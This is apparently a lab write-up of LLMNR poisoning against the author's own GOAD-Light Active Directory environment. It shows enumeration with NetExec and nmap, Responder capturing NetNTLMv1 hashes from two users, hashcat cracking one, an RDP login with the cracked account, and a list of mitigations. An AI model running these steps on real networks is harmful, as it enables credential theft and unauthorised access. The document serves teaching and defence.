### LLMNR Poisoning Technique

# Environment : GOAD-Light

# LLMNR Poisoning theory

In this walkthrought I will explain the theory behind LLMNR Poisoning and then we will use this technique to get a foothold on my own GOAD-Light environment.

LLMNR stands for Link-Local Multicast Name Resolution. Windows environments have many name resolution protocols such as DNS, LLMNR or NetBIOS-NT. LLMNR is a protocol that allows computers on the same local network to resolve hostname when DNS fails.

Here's the steps needed for a LLMNR Poisoning to work :

1/ The user sends a name to be resolved
2/ DNS fails to resolve that name and respond with an error
3/ The user sends a LLMNR query to other computers
4/ Responder on the attacker machine poisons the query. It means it responds to the user that he's the machine with that name and responder accepts the user's hash
5/ Responder sends a error response to the client

Even if the user has LLMNR activated, it won't obligatory make the poisoning sucessful for an attacker (see the mitigation part). Now that we have the theory, let's practice a bit !

# LLMNR Poisoning application

We start the GOAD-Light environment and we enumerate the network with NetExec

```bash
└─$ nxc smb 192.168.56.0/24
SMB         192.168.56.11   445    WINTERFELL       [*] Windows 10 / Server 2019 Build 17763 x64 (name:WINTERFELL) (domain:north.sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         192.168.56.22   445    CASTELBLACK      [*] Windows 10 / Server 2019 Build 17763 x64 (name:CASTELBLACK) (domain:north.sevenkingdoms.local) (signing:False) (SMBv1:None)
SMB         192.168.56.10   445    KINGSLANDING     [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING) (domain:sevenkingdoms.local) (signing:True) (SMBv1:None) (Null Auth:True)
Running nxc against 256 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

The environment is composed by 3 machines. 2 machines are part of the north.sevenkingdoms.local domain (WINTERFELL and CASTELBLACK) and the other one is part of the sevenkingdoms.local parent domain (KINGSLANDING), certainly the DC of this domain. Using nmap, let's discover the DC of the child domain.

```bash
└─$ nmap -sV -iL GOAD_IPS.txt
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-02 07:12 -0800
Nmap scan report for 192.168.56.11
Host is up (0.00012s latency).
Not shown: 986 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-02 15:12:44Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: sevenkingdoms.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: sevenkingdoms.local, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
5986/tcp open  ssl/wsmans?
MAC Address: 08:00:27:C0:DB:61 (Oracle VirtualBox virtual NIC)
Service Info: Host: WINTERFELL; OS: Windows; CPE: cpe:/o:microsoft:windows

Nmap scan report for 192.168.56.22
Host is up (0.000088s latency).
Not shown: 992 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
80/tcp   open  http          Microsoft IIS httpd 10.0
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
1433/tcp open  ms-sql-s      Microsoft SQL Server 2019 15.00.2000
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
5986/tcp open  ssl/wsmans?
MAC Address: 08:00:27:D3:46:D1 (Oracle VirtualBox virtual NIC)
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Nmap scan report for 192.168.56.10
Host is up (0.00017s latency).
Not shown: 985 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-02 15:12:50Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: sevenkingdoms.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sevenkingdoms.local, Site: Default-First-Site-Name)
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: sevenkingdoms.local, Site: Default-First-Site-Name)
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: sevenkingdoms.local, Site: Default-First-Site-Name)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
5986/tcp open  ssl/wsmans?
MAC Address: 08:00:27:58:A3:D3 (Oracle VirtualBox virtual NIC)
Service Info: Host: KINGSLANDING; OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 3 IP addresses (3 hosts up) scanned in 58.24 seconds
```

WINTERFELL is more likely to be the DC of this child domain as it has kerberos service port open. As we focus on LLMNR Poisoning, we sniff the network using Responder, looking for LLMNR queries.

```bash
└─$ sudo responder -I vboxnet0 -A 
                                         __
  .----.-----.-----.-----.-----.-----.--|  |.-----.----.
  |   _|  -__|__ --|  _  |  _  |     |  _  ||  -__|   _|
  |__| |_____|_____|   __|_____|__|__|_____||_____|__|
                   |__|

[...]

[+] Listening for events...                                                                                                                                                                                                                 

[Analyze mode: ICMP] You can ICMP Redirect on this network.
[Analyze mode: ICMP] This workstation (192.168.56.1) is not on the same subnet than the DNS server (192.168.1.254).
[Analyze mode: ICMP] Use `python tools/Icmp-Redirect.py` for more details.
[!] Error starting TCP server on port 389, check permissions or other servers running.
[+] Responder is in analyze mode. No NBT-NS, LLMNR, MDNS requests will be poisoned.
[!] Error starting TCP server on port 53, check permissions or other servers running.
[...]
[Analyze mode: LLMNR] Request by 192.168.56.11 for Bravos, ignoring
[Analyze mode: LLMNR] Request by fe80::e9b3:5ed3:2420:ef3b for Bravos, ignoring
[Analyze mode: LLMNR] Request by 192.168.56.11 for Bravos, ignoring
[Analyze mode: LLMNR] Request by fe80::e9b3:5ed3:2420:ef3b for Bravos, ignoring
[Analyze mode: LLMNR] Request by 192.168.56.11 for Bravos, ignoring
[Analyze mode: LLMNR] Request by fe80::e9b3:5ed3:2420:ef3b for Meren, ignoring
[Analyze mode: LLMNR] Request by fe80::e9b3:5ed3:2420:ef3b for Meren, ignoring
[Analyze mode: LLMNR] Request by 192.168.56.11 for Meren, ignoring
[Analyze mode: LLMNR] Request by 192.168.56.11 for Meren, ignoring
[...]
[+] Exiting...
```

Note: We initially use Responder in analyse mode, so that we can look for LLMNR queries and so that it doesn't poison queries yet. 
Now that we know that LLMNR queries are sent, let's poison the queries !

```bash
[*] [LLMNR]  Poisoned answer sent to fe80::e9b3:5ed3:2420:ef3b for name Bravos
[*] [LLMNR]  Poisoned answer sent to 192.168.56.11 for name Bravos
[SMB] NTLMv1-SSP Client   : fe80::e9b3:5ed3:2420:ef3b
[SMB] NTLMv1-SSP Username : NORTH\robb.stark
[SMB] NTLMv1-SSP Hash     : robb.stark::NORTH:3B035B9CE9ABE65E00000000000000000000000000000000:C965A1282460DA14C22873CF408478F0E27D6E1F398BCC44:3896357b6a7b64fb
[...]
[*] [LLMNR]  Poisoned answer sent to fe80::e9b3:5ed3:2420:ef3b for name Meren
[*] [LLMNR]  Poisoned answer sent to 192.168.56.11 for name Meren
[*] [MDNS] Poisoned answer sent to 192.168.56.11   for name Meren.local
[*] [LLMNR]  Poisoned answer sent to fe80::e9b3:5ed3:2420:ef3b for name Meren
[*] [MDNS] Poisoned answer sent to fe80::e9b3:5ed3:2420:ef3b for name Meren.local
[*] [LLMNR]  Poisoned answer sent to 192.168.56.11 for name Meren
[*] [MDNS] Poisoned answer sent to 192.168.56.11   for name Meren.local
[*] [MDNS] Poisoned answer sent to fe80::e9b3:5ed3:2420:ef3b for name Meren.local
[*] [MDNS] Poisoned answer sent to 192.168.56.11   for name Meren.local
[*] [MDNS] Poisoned answer sent to fe80::e9b3:5ed3:2420:ef3b for name Meren.local
[SMB] NTLMv1-SSP Client   : fe80::e9b3:5ed3:2420:ef3b
[SMB] NTLMv1-SSP Username : NORTH\eddard.stark
[SMB] NTLMv1-SSP Hash     : eddard.stark::NORTH:30AAC72D8F3FBC1900000000000000000000000000000000:CAB4D95ABDAE36BA4C2947D414AA4DFD2080196A0BC5C25C:4c6059d8a18503fa
```

We get 2 netNTLMv1 hashes from 2 different users, which confirms that the LLMNR poisoning worked. Now that we have 2 hashes, we can either try to crack them offline, which we'll do or use it for others attacks such as SMB Relay. We launch hashcat

```bash
└─$ hashcat -m 5500 -a 0 NTLMHash.txt /usr/share/wordlists/rockyou.txt                                                                                        
hashcat (v7.1.2) starting

[...]
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5500 (NetNTLMv1 / NetNTLMv1+ESS)
Hash.Target......: robb.stark::NORTH:3b035b9ce9abe65e00000000000000000...7b64fb
Time.Started.....: Wed Dec  2 08:25:50 2026 (0 secs)
Time.Estimated...: Wed Dec  2 08:25:50 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  7867.9 kH/s (0.18ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 1310720/14344385 (9.14%)
Rejected.........: 0/1310720 (0.00%)
Restore.Point....: 1294336/14344385 (9.02%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: sharda2 -> saytrang
Hardware.Mon.#01.: Temp: 83c Util: 20%

Started: Wed Dec  2 08:25:49 2026
Stopped: Wed Dec  2 08:25:52 2026
                                                                                                                                                                                                                                            
┌──(lika㉿KALI)-[~]
└─$ hashcat -m 5500 NTLMHash.txt --show                          
robb.stark::NORTH:3b035b9ce9abe65e00000000000000000000000000000000:c965a1282460da14c22873cf408478f0e27d6e1f398bcc44:3896357b6a7b64fb:[REDACTED]
```

We can then confirm by connecting to its user session, using xfreerdp

```bash
└─$ xfreerdp /v:192.168.56.11 /u:robb.stark /d:north.sevenkingdoms.local /p:[REDACTED] /dynamic-resolution
```

A graphical session should open, proving the password cracking. We saw one of the useful use of LLMNR poisoning ! 

Remember, we caught another NTLMv1 hash, so let's try to crack it the same way we did for the previous one. 

```bash
└─$ hashcat -m 5500 -a 0 NTLMHash.txt /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting

[...]        

Session..........: hashcat                                
Status...........: Exhausted
Hash.Mode........: 5500 (NetNTLMv1 / NetNTLMv1+ESS)
Hash.Target......: eddard.stark::NORTH:30aac72d8f3fbc19000000000000000...8503fa
Time.Started.....: Wed Dec  2 08:42:20 2026 (1 sec)
Time.Estimated...: Wed Dec  2 08:42:21 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  8414.3 kH/s (0.18ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 0/1 (0.00%) Digests (total), 0/1 (0.00%) Digests (new)
Progress.........: 14344385/14344385 (100.00%)
Rejected.........: 0/14344385 (0.00%)
Restore.Point....: 14344385/14344385 (100.00%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: #!hottie -> $HEX[042a0337c2a156616d6f732103]
Hardware.Mon.#01.: Temp: 79c Util: 25%

Started: Wed Dec  2 08:42:19 2026
Stopped: Wed Dec  2 08:42:23 2026
```

Hashcat could not match the password hash with one from our wordlist. It means even though the poisoning steps works perfectly, if the password isn't weak enough, we won't be able to crack it, even with a huge wordlist. Others techniques such as SMB Relay, could still be tried.

# Mitigations 

Many mitigations can be set up :

- Disable LLMNR through Group Policy
- Disable NetBIOS over TCP/IP, where it isn't needed
- Restrict NTLM authentication and prefer Kerberos authentication
- Enforce strong password and appropriate account lockout policies
- Monitor suspicious multicast response and unexpected NTLM authentication attempts
